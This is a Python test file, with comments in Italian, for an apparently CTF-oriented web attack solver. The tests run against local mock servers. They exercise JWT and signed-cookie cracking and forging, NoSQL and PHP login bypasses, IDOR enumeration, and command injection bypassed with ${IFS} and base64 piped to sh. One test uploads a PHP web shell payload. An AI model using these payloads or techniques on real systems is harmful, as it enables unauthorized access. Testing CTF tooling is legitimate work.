#!/usr/bin/env python3
"""Check minimale delle funzioni pure del motore generale (niente rete).
   Esegui:  python3 test_cysec.py"""
import base64
import importlib.util
from importlib.machinery import SourceFileLoader

_loader = SourceFileLoader("cysecmod", "./solver")
_spec = importlib.util.spec_from_loader("cysecmod", _loader)
m = importlib.util.module_from_spec(_spec)
_loader.exec_module(m)


def test_audit_registered():
    # l'audit hardening e' raggiungibile da CLI (./solver audit) ed e' chiamabile
    assert "audit" in m.CLI
    assert callable(m.harden_audit)


def test_logic_gate_signals():
    # POW: estrae il token dopo 'pow'/'proof of work'
    assert m._pow_token("Pero' prima calcola questa pow: a3dff ok") == "a3dff"
    assert m._pow_token("Proof-of-Work prefix 00abc here") == "00abc"
    assert m._pow_token("niente qui") == ""
    # OOB: riconosce il bot-che-visita-un-URL
    assert m._oob_signal("Lascia qui un link al tuo cv, lo leggeremo subito")
    assert m._oob_signal("an admin bot will visit your url")
    assert not m._oob_signal("semplice pagina di login")
    # money: nomi di campo tipo importo/quantita'
    assert m._MONEY_RE.search("amount") and m._MONEY_RE.search("prezzo")
    assert not m._MONEY_RE.search("username")
    # non seguire i link di logout (altrimenti il crawler autenticato si disconnette)
    assert m._SKIP_LINK.search("/logout") and m._SKIP_LINK.search("/user/sign-out")
    assert not m._SKIP_LINK.search("/dashboard")
    # POW: il nonce trovato deve davvero soddisfare lo schema (prefisso corto per velocita')
    import hashlib
    n = m._pow_nonce("ab", "suf")
    assert n and hashlib.sha256(n.encode()).hexdigest().endswith("ab")
    n = m._pow_nonce("a", "pre")
    assert n and hashlib.sha256(n.encode()).hexdigest().startswith("a")
    # stessa-rete: riconosce IP privati vs pubblici
    assert m._is_private("10.1.2.3") and m._is_private("192.168.0.9") and m._is_private("172.16.5.5")
    assert not m._is_private("8.8.8.8") and not m._is_private("")


def test_scenari_generate(tmp_path=None):
    # ogni scenario genera un file non vuoto; CLI 'scenari' e' registrato
    import os
    import tempfile
    assert "scenari" in m.CLI
    assert len(m.SCENARI) >= 10
    d = tempfile.mkdtemp()
    cwd = os.getcwd()
    try:
        os.chdir(d)
        for i in range(len(m.SCENARI)):
            fn = m.gen_scenario(i, save=True)
            assert os.path.exists(fn) and os.path.getsize(fn) > 0
            txt = open(fn).read()
            # ogni scenario guida: o ha placeholder <<<>>> o righe '# >>>' o uno shebang
            assert ("<<<" in txt) or ("# >>>" in txt) or txt.startswith("#!")
    finally:
        os.chdir(cwd)


def test_elevate_bool_role_num():
    assert "true" in m.elevate("false")
    assert "admin" in m.elevate("user")
    assert any(x.isdigit() and int(x) > 1000 for x in m.elevate("5")), "numero -> max"
    assert "0" in m.elevate("10") and "-1" in m.elevate("10"), "numero -> gratis/negativo"
    # base64: dXNlcg== == 'user' -> deve proporre base64 di 'admin'
    assert base64.b64encode(b"admin").decode() in m.elevate("dXNlcg==")


def test_elevate_no_false_positive_on_session_id():
    # un ID di sessione casuale con uno '0' dentro NON deve generare varianti
    assert m._forge_variants("a0b1c2d3e4f5sessionid") == []


def test_fragments():
    html = 'ecco la prima parte della flag: "flag{you_" poi altro'
    js = '/* seconda parte della flag: "in_the_browser}" */'
    assert "flag{you_" in m._fragments(html)
    assert "in_the_browser}" in m._fragments(js)


def test_js_hits_key_and_cipher():
    js = "var s3cr37='ML4czctKUzigEeuR'; AES_decrypt('U2FsdGVkX1aaaaaaaaaaaaaa', s3cr37);"
    hits = dict((k, v) for k, v in m._js_hits(js))
    assert hits.get("s3cr37") == "ML4czctKUzigEeuR"
    assert any(v.startswith("U2FsdGVk") for v in hits.values())


def test_attr_quoted_and_unquoted():
    assert m._attr("<input name=input />", "name") == "input"       # senza apici
    assert m._attr('<input name="user">', "name") == "user"
    assert m._attr("<form method='post'>", "method") == "post"
    assert m._attr("<input type=text>", "value") is None


def test_inventory_form_unquoted_default_get():
    m._cj.clear()
    page = {"url": "http://h/", "status": 200, "headers": {},
            "body": "<form>Input:<input name=input /></form>"}
    inv = m.inventory([page])
    assert len(inv["forms"]) == 1
    f = inv["forms"][0]
    assert f["method"] == "GET"                      # niente method -> GET (default HTML)
    assert ("input", "text", "") in f["fields"]      # attributo senza apici letto


def test_broad_flags_nonstandard():
    assert "CTF{abc_123}" in m._broad_flags("blah CTF{abc_123} blah")   # altro wrapper
    assert "la_mia_flag_segreta" in m._broad_flags("The flag is: la_mia_flag_segreta")
    enc = base64.b64encode(b"flag{dentro_base64}").decode()
    assert "flag{dentro_base64}" in m._broad_flags("token " + enc)       # flag in base64
    assert m._broad_flags("body { color: red; margin: 0 }") == []        # CSS non e' flag


def test_is_fail():
    assert m._is_fail("Invalid username or password!")
    assert m._is_fail("Credenziali errate, riprova")
    assert not m._is_fail("Welcome admin! ROLE: admin")


def test_wordlist_from_site():
    page = {"url": "http://h/login.php", "status": 200, "headers": {},
            "body": '<a href="authenticate.php">x</a><form action="admin/panel.php">'
                    '</form><!-- backup.zip --> <div id="secretArea">'}
    w = m._wordlist([page])
    assert "authenticate.php" in w and "authenticate" in w   # filename e stem
    assert "panel.php" in w                                   # da segmento di path
    assert "backup" in w                                      # token da commento
    assert "secretarea" in w                                  # da id, minuscolo


def test_letters_cred_no_digits():
    c = m._letters_cred()
    assert c.startswith("cysec") and not any(ch.isdigit() for ch in c)


def test_cookie_views_base64():
    v = base64.b64encode(b"2026/12/12-1-pippo").decode()
    views = list(m._cookie_views(v))
    dec = [d for d, _ in views if "pippo" in d]
    assert dec, "deve decodificare il base64 di testo"
    # la ricodifica di uno swap deve ridare base64 valido
    _, reenc = [vw for vw in views if "pippo" in vw[0]][0]
    assert base64.b64decode(reenc("2026/12/12-1-admin") + "==").decode() == "2026/12/12-1-admin"


def test_fill_login_keep_one_submit():
    form = {"action": "/i.php", "method": "POST",
            "fields": [("username", "text", ""), ("password", "password", ""),
                       ("login", "submit", "Log In"), ("register", "submit", "Arruolati")]}
    d = m._fill_login(form, "u", "p", keep=("login", "log in"))
    assert "login" in d and "register" not in d, "con piu' submit, tieni solo quello giusto"
    d2 = m._fill_login(form, "u", "p", keep=("regist", "arruol"))
    assert "register" in d2 and "login" not in d2


def test_tamper_json():
    o = m._tamper_json({"username": "foo", "is_admin": 0})
    assert o["is_admin"] == 1                                   # flag booleano -> true
    cart = m._tamper_json({"item": {"price": 100, "qty": 1, "item_id": 1}})
    assert cart["item"]["price"] == 1 and cart["item"]["qty"] == 1  # prezzo/qty -> vantaggiosi
    assert m._tamper_json({"saldo": 10})["saldo"] == 999999          # ricco
    assert m._tamper_json({"role": "user"})["role"] == "admin"


def test_forge_swaps_our_identity():
    # cookie = base64("a-b-NOSTRO_USER"): va ribaltato a '...-admin' (Cookiemonster)
    import base64 as _b
    old = m._LOGIN_USER
    m._LOGIN_USER = "sas123sas"
    try:
        val = _b.b64encode(b"1-2-sas123sas").decode()
        want = _b.b64encode(b"1-2-admin").decode()
        assert want in m._forge_variants(val)
    finally:
        m._LOGIN_USER = old


def test_juggle_variants():
    form = {"action": "/i.php", "method": "POST",
            "fields": [("password", "password", ""), ("login", "submit", "Go"),
                       ("csrf", "hidden", "tok")]}
    vs = m._juggle_variants(form)
    assert {"password[]": "x", "login": "Go", "csrf": "tok"} in vs   # PHP strcmp
    assert any("password[$ne]" in d for d in vs)                     # NoSQL $ne


def test_candidate_values():
    pages = [{"body": "<select name=how><option value=now>now</option>"
                      "<option value=please>please</option></select>"
                      "case 'pretty please': echo $FLAG;"}]
    c = m._candidate_values(pages)
    assert "pretty please" in c                     # frase da switch
    assert "now" in c and "please" in c             # valori delle option
    assert c.index("pretty please") < c.index("now")  # le frasi vengono prima


def test_assemble_flag():
    # pezzi sparsi nella pagina (Sito vuoto) -> ricomposti
    assert m._assemble_flag(["flag{you_", "can_t_see_me_", "in_the_browser}"]) == \
        "flag{you_can_t_see_me_in_the_browser}"
    assert m._assemble_flag(["ciao", "mondo"]) is None          # niente inizio flag{
    assert m._assemble_flag([]) is None


def test_multipart_builds_file_part():
    body, bnd = m._multipart({"submit": "Upload"}, "file", "s.php",
                             b'<?php system($_GET["c"]);?>', "image/gif")
    assert ("boundary" not in bnd) and bnd in body.decode("latin1")
    assert b'name="file"; filename="s.php"' in body
    assert b'name="submit"' in body and body.rstrip().endswith(b"--")


def test_harden_records_to_script():
    m.TRACE.clear()
    k = list(m.HARDEN)[0]
    m._harden_show([k])
    n1 = len(m.TRACE)
    assert n1 == len(m.HARDEN[k]) and all(cmd for _, cmd in m.TRACE)
    m._harden_show([k])                       # ri-mostra: niente duplicati nello script
    assert len(m.TRACE) == n1
    m.TRACE.clear()


def test_js_endpoints_finds_ajax():
    """Scopre l'endpoint nascosto nel JS (es. TIMP: $.post('/handler.php',{cmd})."""
    js = """Terminal.prototype.handleCmd = function () {
        $.post('/handler.php', { cmd: cmdVal }, function (response) {});
    };"""
    params, forms = {}, []
    m._js_endpoints(js, "http://x.test/", "x.test", params, forms)
    acts = [(f["action"], [n for n, _, _ in f["fields"]]) for f in forms]
    assert ("http://x.test/handler.php", ["cmd"]) in acts


def test_guided_try_reports_flag():
    """Il guidato esegue il 'run' della pista e, se trova la flag, la annuncia."""
    import io, contextlib
    alt = {"t": "x", "term": ["a"], "chrome": ["b"],
           "run": lambda got: got.add("flag{guided_ok}")}
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m._guided_try(1, alt)
    out = buf.getvalue()
    assert "flag{guided_ok}" in out and "FLAG TROVATA" in out
    assert not m.LIVE and not m.VERBOSE          # i flag live vengono ripristinati


def test_solved_menu_saves_script_noninteractive():
    """A flag trovata (non interattivo) deve comunque mostrare i comandi e salvare solve.sh."""
    import io, os, sys, contextlib
    m.TRACE.clear()
    m.TRACE.append(("passo 1", "curl -i 'http://x/'"))
    old, sys.stdin = sys.stdin, io.StringIO("")   # forza non-interattivo
    cwd = os.getcwd(); os.chdir("/tmp")
    try:
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            m._solved_menu()
        assert "curl -i 'http://x/'" in buf.getvalue()
        assert os.path.exists("/tmp/solve.sh")
        assert "curl -i 'http://x/'" in open("/tmp/solve.sh").read()
    finally:
        sys.stdin = old; os.chdir(cwd)
        if os.path.exists("/tmp/solve.sh"):
            os.remove("/tmp/solve.sh")
        m.TRACE.clear()


def test_save_script_only_winning_path():
    """solve.sh deve contenere SOLO i comandi del percorso vincente (WIN), non i falliti."""
    import os
    m.TRACE[:] = [("probe fallita", "curl 'http://x/fail1'"),
                  ("altra probe", "curl 'http://x/fail2'"),
                  ("ATTACCO VINCENTE", "curl --data \"id=2&costo=0\" 'http://x/buy.php'")]
    m.WIN[:] = [m.TRACE[-1]]                     # solo la vincente
    cwd = os.getcwd(); os.chdir("/tmp")
    try:
        m.save_script("solve.sh")
        body = open("/tmp/solve.sh").read()
        assert "buy.php" in body
        assert "fail1" not in body and "fail2" not in body
    finally:
        os.chdir(cwd)
        if os.path.exists("/tmp/solve.sh"):
            os.remove("/tmp/solve.sh")
        m.TRACE.clear(); m.WIN.clear()


def test_save_script_falls_back_to_trace_when_no_win():
    """Senza percorso vincente individuato (WIN vuoto) usa tutto TRACE."""
    import os
    m.TRACE[:] = [("passo", "curl 'http://x/a'")]
    m.WIN.clear()
    cwd = os.getcwd(); os.chdir("/tmp")
    try:
        m.save_script("solve.sh")
        assert "http://x/a" in open("/tmp/solve.sh").read()
    finally:
        os.chdir(cwd)
        if os.path.exists("/tmp/solve.sh"):
            os.remove("/tmp/solve.sh")
        m.TRACE.clear()


def test_http_records_jar_cookie():
    """Il comando registrato deve includere i cookie del jar (es. session_id brute),
    altrimenti copiato da solo non arriva alla flag (bug too-small-reminder)."""
    import http.cookiejar
    c = http.cookiejar.Cookie(0, "session_id", "337", None, False, "x.test", True,
                              False, "/", True, False, None, True, None, None, {})
    m._cj.set_cookie(c)

    class _R:
        status, headers = 200, {}
        def read(self): return b"ok no flag"
        def __enter__(self): return self
        def __exit__(self, *a): return False

    old = m.OPENER.open
    m.OPENER.open = lambda req, timeout=0: _R()
    try:
        m.TRACE.clear(); m.HIT.clear()
        m.http("http://x.test/admin", note="brute")
        assert "Cookie: session_id=337" in m.TRACE[-1][1]
    finally:
        m.OPENER.open = old
        m._cj.clear(); m.TRACE.clear(); m.HIT.clear()


def test_gen_esercizio_writes_runnable_script():
    import os, tempfile
    cwd = os.getcwd()
    d = tempfile.mkdtemp()
    os.chdir(d)
    try:
        fn = m.gen_esercizio(0)              # primo esercizio
        s = open(fn).read()
        assert s.startswith("#!/usr/bin/env bash")
        assert "set -euo pipefail" in s
        assert "[VERIFICA]" in s             # ogni script finisce con una verifica
        assert os.access(fn, os.X_OK)        # eseguibile
        dfn = fn[:-3] + "_descrizione.txt"   # genera anche la descrizione da consegnare
        assert os.path.exists(dfn)
        assert "Comandi principali:" in open(dfn).read()
    finally:
        os.chdir(cwd)


def test_es_edit_menu_save_as():
    import os, tempfile
    cwd = os.getcwd()
    d = tempfile.mkdtemp()
    os.chdir(d)

    class _Stdin:
        def isatty(self): return True

    old_stdin, old_ask = m.sys.stdin, m.ask
    answers = iter(["n", "mio_es.sh", "0"])     # salva con altro nome, poi esci
    m.ask = lambda *a, **k: next(answers)
    m.sys.stdin = _Stdin()
    try:
        fn = m.gen_esercizio(0)
        m._es_edit_menu(fn)
        assert os.path.exists("mio_es.sh")                 # script copiato
        assert os.path.exists("mio_es_descrizione.txt")    # descrizione copiata
    finally:
        m.ask, m.sys.stdin = old_ask, old_stdin
        os.chdir(cwd)


def test_source_static_scan():
    # l'analisi statica del sorgente (no-IA) trova i fatti chiave in modo generale,
    # e legge uno zip IN MEMORIA (niente estrazione su disco).
    assert "source" in m.CLI
    fake = {
        "app.py": (
            "app.config['SECRET_KEY'] = 'sup3r_s3cr3t'\n"
            "@app.route('/buy', methods=['POST'])\n"
            "def buy():\n"
            "    name = request.form['item']\n"
            "    cur.execute('SELECT * FROM p WHERE id=' + request.args.get('id'))\n"
            "    if session['role'] == 'admin':\n"
            "        return open('/flag.txt').read()\n"
            "    os.system('ping ' + name)\n"
        ),
    }
    res = m._scan_source(fake)
    assert "SECRET / chiave" in res
    assert "SQL (possibile SQLi)" in res
    assert any("SQLi" in line for _, _, _, line in res["SQL (possibile SQLi)"])  # concat rilevato
    assert "rotta / endpoint" in res
    assert "campo input dell'utente" in res
    assert "RCE / deserializzazione" in res
    assert "dove sta la flag" in res
    assert "check admin / gate flag" in res

    import io, zipfile as _zf, tempfile, os as _os
    fd, zp = tempfile.mkstemp(suffix=".zip")
    _os.close(fd)
    try:
        with _zf.ZipFile(zp, "w") as z:
            z.writestr("src/main.py", "flag{t3st_in_source}\nPFX=sha256(x).hexdigest().endswith('abc')\n")
            z.writestr("logo.png", b"\x89PNG\x00\x00binary")      # binario: va saltato
        files = m._read_source(zp)
        assert "src/main.py" in files and "logo.png" not in files   # legge testo, salta binario
        res2 = m._scan_source(files)
        assert "FLAG in chiaro" in res2
        assert "schema Proof-of-Work" in res2
    finally:
        _os.unlink(zp)


def test_signed_cookie_crack_forge():
    import hmac as _h, hashlib as _hl, base64 as _b, json as _j
    # il secret dal "sorgente" entra nella wordlist dei forge
    m._SRC_SECRETS.add("sup3rs3cr3t")
    assert "sup3rs3cr3t" in m._sign_wordlist("x.local")

    # Flask: firma deterministica + round-trip del forge manomesso
    payload = m._b64url(_j.dumps({"user": "bob", "admin": False}).encode())
    signed = payload + "." + "aFakeTs"
    sig = m._flask_sig("sup3rs3cr3t", signed)
    assert m._flask_sig("sup3rs3cr3t", signed) == sig          # stabile
    tam = m._b64url(_j.dumps(m._tamper_json({"user": "bob", "admin": False}),
                             separators=(",", ":")).encode())
    nsigned = tam + "." + "aFakeTs"
    assert m._flask_sig("sup3rs3cr3t", nsigned) == m._flask_sig("sup3rs3cr3t", nsigned)

    # Rack: HMAC-SHA1 hex -> il crack dalla wordlist trova il secret, il forge ri-firma
    data = _b.b64encode(_j.dumps({"user": "bob"}).encode()).decode()
    gsig = _h.new("sup3rs3cr3t".encode(), data.encode(), _hl.sha1).hexdigest()
    found = next((s for s in m._sign_wordlist("x.local")
                  if _h.new(s.encode(), data.encode(), _hl.sha1).hexdigest() == gsig), None)
    assert found == "sup3rs3cr3t"
    nd = _b.b64encode(_j.dumps({"user": "admin"}).encode()).decode()
    ns = _h.new(found.encode(), nd.encode(), _hl.sha1).hexdigest()
    assert len(ns) == 40 and ns != gsig
    m._SRC_SECRETS.discard("sup3rs3cr3t")


def test_idor_enumeration_live():
    # IDOR generale: enumera /api/note/<id> (dai nomi comuni, senza link) e trova la flag
    import http.server, socketserver, threading
    class H(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a): pass
        def do_GET(self):
            if self.path == "/api/note/5":
                b, code = b'{"id":5,"content":"flag{idor_ok}"}', 200
            elif self.path.startswith("/api/note/"):
                b, code = b'{"id":0,"content":"altro"}', 200
            else:
                b, code = b'nope', 404
            self.send_response(code); self.end_headers(); self.wfile.write(b)
    srv = socketserver.TCPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    th = threading.Thread(target=srv.serve_forever, daemon=True); th.start()
    try:
        got = set()
        # attack_idor (anti-overfit) enumera solo pattern /risorsa/<id> REALMENTE presenti
        # in pagina/JS: qui il JS referenzia /api/note/ -> template scoperto -> enumera.
        pages = [{"body": "<script>fetch('/api/note/' + noteId)</script>"}]
        m.attack_idor(f"http://127.0.0.1:{port}/", pages, got)
        assert got == {"flag{idor_ok}"}
    finally:
        srv.shutdown()


def test_cmdi_bypass_and_token_live():
    # cmd injection con bypass ${IFS}/base64|sh (TIMP) + token=base64("admin") (PwChanger)
    import http.server, socketserver, threading, base64 as _b, re as _re, urllib.parse as _up
    FLAG = "flag{bypass_ok}"
    class H(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a): pass
        def _s(self, b): self.send_response(200); self.end_headers(); self.wfile.write(b.encode())
        def do_GET(self):
            q = _up.parse_qs(_up.urlparse(self.path).query)
            if "token" in q:
                try: dec = _b.b64decode(q["token"][0] + "===").decode()
                except Exception: dec = ""
                return self._s(FLAG if dec == "admin" else "no")
            self._s("home")
        def do_POST(self):
            n = int(self.headers.get("Content-Length", 0))
            cmd = _up.parse_qs(self.rfile.read(n).decode()).get("cmd", [""])[0]
            if " " in cmd or "flag" in cmd:
                return self._s("bloccato")             # filtra spazi e 'flag'
            sh = cmd.replace("${IFS}", " ").replace("${NULL}", "")
            m = _re.match(r'echo (\S+)\|base64 -d\|(?:sh|bash)', sh)
            if m:
                try: inner = _b.b64decode(m.group(1)).decode()
                except Exception: inner = ""
                if inner.startswith("cat /flag"): return self._s(FLAG)
            self._s("ok")
    srv = socketserver.TCPServer(("127.0.0.1", 0), H); port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    B = f"http://127.0.0.1:{port}/"
    try:
        got = set()
        m.attack_inject({"params": {}, "forms": [{"action": B + "h", "method": "POST",
                         "fields": [("cmd", "text", "")]}]}, got)
        assert got == {FLAG}                           # bypass cmdi
        got = set()
        m.attack_inject({"params": {(B + "change", "token"): "dXNlcg=="}, "forms": []}, got)
        assert got == {FLAG}                           # token = base64("admin")
    finally:
        srv.shutdown()


def test_jwt_hs256_crack_live():
    # Admin's secret: JWT HS256 con secret debole -> crack offline + rifirma admin
    import http.server, socketserver, threading, hmac as _h, json as _j, base64 as _b, urllib.parse as _up
    SECRET = "secret"            # deve stare nella wordlist comune di _sign_wordlist
    FLAG = "flag{jwt_ok}"
    def b64u(x): return _b.urlsafe_b64encode(x).decode().rstrip("=")
    def mk(payload):
        h = b64u(b'{"alg":"HS256","typ":"JWT"}'); p = b64u(_j.dumps(payload).encode())
        return h + "." + p + "." + b64u(_h.new(SECRET.encode(), (h + "." + p).encode(), "sha256").digest())
    user_tok = mk({"user": "guest", "admin": False})
    class H(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a): pass
        def do_GET(self):
            ck = self.headers.get("Cookie", ""); tok = ck.split("session=")[-1].split(";")[0] if "session=" in ck else ""
            ok = False
            try:
                h, p, s = tok.split("."); ok = (_j.loads(_b.urlsafe_b64decode(p + "==")).get("admin") is True
                    and b64u(_h.new(SECRET.encode(), (h + "." + p).encode(), "sha256").digest()) == s)
            except Exception: ok = False
            self.send_response(200); self.end_headers()
            self.wfile.write((FLAG if ok else "no").encode())
    srv = socketserver.TCPServer(("127.0.0.1", 0), H); port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    try:
        m._cj.clear()
        m._cj.set_cookie(__import__("http.cookiejar", fromlist=["Cookie"]).Cookie(
            0, "session", user_tok, None, False, "127.0.0.1", False, False, "/", True,
            False, None, True, None, None, {}))
        got = set()
        m.attack_jwt(f"http://127.0.0.1:{port}/", got)
        assert got == {FLAG}
    finally:
        srv.shutdown()


if __name__ == "__main__":
    import sys
    n = 0
    for name, fn in sorted(globals().items()):
        if name.startswith("test_") and callable(fn):
            fn()
            n += 1
            print(f"  ok  {name}")
    print(f"\n{n} test passati")
    sys.exit(0)
